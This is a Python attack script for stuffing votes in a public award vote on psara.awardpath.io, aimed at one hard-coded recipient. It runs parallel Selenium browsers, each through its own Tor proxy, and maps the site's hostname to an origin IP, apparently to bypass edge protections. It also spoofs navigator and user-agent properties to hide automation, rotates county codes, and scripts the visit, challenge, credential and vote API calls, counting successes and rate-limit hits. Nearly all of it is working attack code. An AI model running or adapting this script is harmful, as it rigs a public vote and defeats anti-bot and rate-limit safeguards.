#!/usr/bin/env python3
"""
browser_scale.py — parallel vote stuffing via origin IP, one browser per Tor lane.
Proves the attack scales: N workers × M cycles, each vote through a distinct IP.
"""
import argparse, json, os, random, sys, threading, time, uuid
from pathlib import Path

AWARD_ID = "730ca8d11a8008ad5a91a43b8f49c051b70e6cac9cab293ca77fca418490f72d"
ORIGIN_IP = "66.96.83.3"
RECIPIENT = "ba2de7fc-b2fa-4f44-ad11-d33c191ae202"
COUNTIES = ["006", "009", "019", "021", "046", "015", "017", "025", "027", "029",
            "031", "033", "035", "037", "039", "041", "043", "045", "047"]

ap = argparse.ArgumentParser()
ap.add_argument("--workers", type=int, default=10)
ap.add_argument("--cycles", type=int, default=2)
ap.add_argument("--start-port", type=int, default=9050)
ap.add_argument("--pace", type=float, default=5.0)
ap.add_argument("--outdir", default=f"/tmp/scale-{int(time.time())}")
args = ap.parse_args()

OUT = Path(args.outdir); OUT.mkdir(parents=True, exist_ok=True)

# thread-safe results
results_lock = threading.Lock()
results = []

def log(msg):
    with results_lock:
        print(msg, flush=True)

def make_driver(proxy_port):
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options
    opts = Options()
    opts.add_argument("--no-sandbox")
    opts.add_argument("--disable-dev-shm-usage")
    opts.add_argument("--window-size=1280,800")
    opts.add_argument("--lang=en-US,en")
    opts.add_argument("--disable-blink-features=AutomationControlled")
    opts.add_experimental_option("excludeSwitches", ["enable-automation"])
    opts.add_experimental_option("useAutomationExtension", False)
    # route psara.awardpath.io to origin IP
    opts.add_argument(f"--host-resolver-rules=MAP psara.awardpath.io {ORIGIN_IP}")
    # Tor SOCKS5 proxy
    opts.add_argument(f"--proxy-server=socks5://127.0.0.1:{proxy_port}")
    driver = webdriver.Chrome(options=opts)
    driver.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {"source": r"""
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
if (!window.chrome) window.chrome = {};
"""})
    driver.execute_cdp_cmd("Network.setUserAgentOverride", {
        "userAgent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
        "acceptLanguage": "en-US,en;q=0.9",
        "platform": "Linux x86_64",
        "userAgentMetadata": {
            "brands": [{"brand":"Google Chrome","version":"156"},{"brand":"Chromium","version":"156"},{"brand":"Not_A Brand","version":"24"}],
            "fullVersionList": [{"brand":"Google Chrome","version":"156.0.0.0"},{"brand":"Chromium","version":"156.0.0.0"},{"brand":"Not_A Brand","version":"24.0.0.0"}],
            "fullVersion": "156.0.0.0", "platform": "Linux",
            "platformVersion": "6.5.0", "architecture": "x86", "model": "", "mobile": False,
        },
    })
    return driver

def page_fetch(driver, method, url, body=None, extra_headers=None):
    body_str = json.dumps(body) if body is not None else None
    driver.execute_script("""
        window.__pf_result = null;
        const [url, method, bodyStr, extraHeaders] = arguments;
        const opts = {
            method: method, credentials: 'include',
            headers: Object.assign({
                'Accept': 'application/json, text/plain, */*',
                'Referer': 'https://psara.awardpath.io/',
                'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-origin',
            }, extraHeaders || {})
        };
        if (bodyStr) { opts.headers['Content-Type'] = 'application/json'; opts.body = bodyStr; }
        fetch(url, opts)
            .then(r => r.text().then(t => { window.__pf_result = {status: r.status, body: t}; }))
            .catch(e => { window.__pf_result = {status: 0, body: String(e)}; });
    """, url, method, body_str, extra_headers or {})
    deadline = time.time() + 60
    while time.time() < deadline:
        res = driver.execute_script("return window.__pf_result;")
        if res is not None:
            return int(res.get("status", 0)), (res.get("body") or "")
        time.sleep(0.1)
    return 0, "timeout"

def worker(wid, port, cycle, county):
    result = {"worker": wid, "port": port, "cycle": cycle, "county": county,
              "status": "started", "vote_id": None, "reason": None}
    driver = None
    try:
        t0 = time.time()
        driver = make_driver(port)
        page_url = (f"https://psara.awardpath.io/vote/public/{AWARD_ID}"
                    f"?view=nominees&pageToken=eop-psara2026&countyCode={county}")
        driver.get(page_url)
        time.sleep(random.uniform(1.5, 3.0))

        device_id = str(uuid.uuid4())
        s, b = page_fetch(driver, "POST", "https://psara.awardpath.io/api/awards/pages/public/eop-psara2026/visit",
                          {"deviceId": device_id})
        if s not in (200, 201):
            result.update(status="visit_fail", reason=f"{s}")
            return result

        s, b = page_fetch(driver, "GET",
                          f"https://psara.awardpath.io/api/awards/public/county-verification/challenge?countyCode={county}")
        if s != 200:
            result.update(status="challenge_fail", reason=f"{s}")
            return result

        s, b = page_fetch(driver, "POST",
                          f"https://psara.awardpath.io/api/awards/public/{AWARD_ID}/credential",
                          {"deviceId": device_id})
        cred = ""
        try: cred = json.loads(b).get("credential", "")
        except Exception: pass
        if not cred:
            result.update(status="credential_fail", reason=f"{s}")
            return result

        s, b = page_fetch(driver, "POST",
                          f"https://psara.awardpath.io/api/awards/public/{AWARD_ID}/nominee-view",
                          {"credential": cred})
        if s not in (200, 201):
            result.update(status="nominee_fail", reason=f"{s}")
            return result

        idem = str(uuid.uuid4())
        s, b = page_fetch(driver, "POST",
                          f"https://psara.awardpath.io/api/awards/public/{AWARD_ID}/vote",
                          {"recipientId": RECIPIENT, "deviceId": cred, "countyCode": county},
                          extra_headers={"Idempotency-Key": idem})
        vote_id = None
        try: vote_id = json.loads(b).get("id")
        except Exception: pass
        if s == 201:
            result.update(status="voted", vote_id=vote_id)
        elif s == 429:
            result.update(status="rate_limited", reason="429")
        else:
            result.update(status="vote_fail", reason=f"{s}:{b[:120]}")
        result["elapsed"] = round(time.time() - t0, 1)
        return result
    except Exception as e:
        result.update(status="exception", reason=str(e)[:200])
        return result
    finally:
        if driver:
            try: driver.quit()
            except Exception: pass

# ---------- run ----------
print(f"[*] {args.workers} workers × {args.cycles} cycles = {args.workers * args.cycles} attempts")
print(f"[*] ports {args.start_port}..{args.start_port + args.workers - 1}")
print(f"[*] outdir {OUT}\n")

for cycle in range(1, args.cycles + 1):
    print(f"=== cycle {cycle}/{args.cycles} ===")
    threads = []
    cycle_results = []
    lock = threading.Lock()

    def run_and_collect(wid, port, county):
        r = worker(wid, port, cycle, county)
        with lock:
            cycle_results.append(r)
        log(f"  w{wid:<3} port {port}  {r['status']:<16} vote_id={r.get('vote_id') or '-'}  {r.get('reason') or ''}")

    for i in range(args.workers):
        wid = i + 1
        port = args.start_port + i
        county = COUNTIES[((cycle - 1) * args.workers + i) % len(COUNTIES)]
        t = threading.Thread(target=run_and_collect, args=(wid, port, county))
        t.start(); threads.append(t)

    for t in threads: t.join()

    ok = sum(1 for r in cycle_results if r["status"] == "voted")
    rl = sum(1 for r in cycle_results if r["status"] == "rate_limited")
    fail = len(cycle_results) - ok - rl
    print(f"  cycle {cycle} result: {ok} voted, {rl} rate-limited, {fail} failed\n")
    results.extend(cycle_results)

    if cycle < args.cycles and args.pace > 0:
        print(f"  pacing {args.pace}s before next cycle...\n")
        time.sleep(args.pace)

# ---------- summary ----------
(OUT / "results.json").write_text(json.dumps(results, indent=2))
total = len(results)
voted = sum(1 for r in results if r["status"] == "voted")
rl = sum(1 for r in results if r["status"] == "rate_limited")
print(f"=== SUMMARY ===")
print(f"  total: {total}")
print(f"  voted: {voted}")
print(f"  rate-limited: {rl}")
print(f"  failed: {total - voted - rl}")
print(f"  success rate: {voted / total * 100:.1f}%")
print(f"  results: {OUT / 'results.json'}")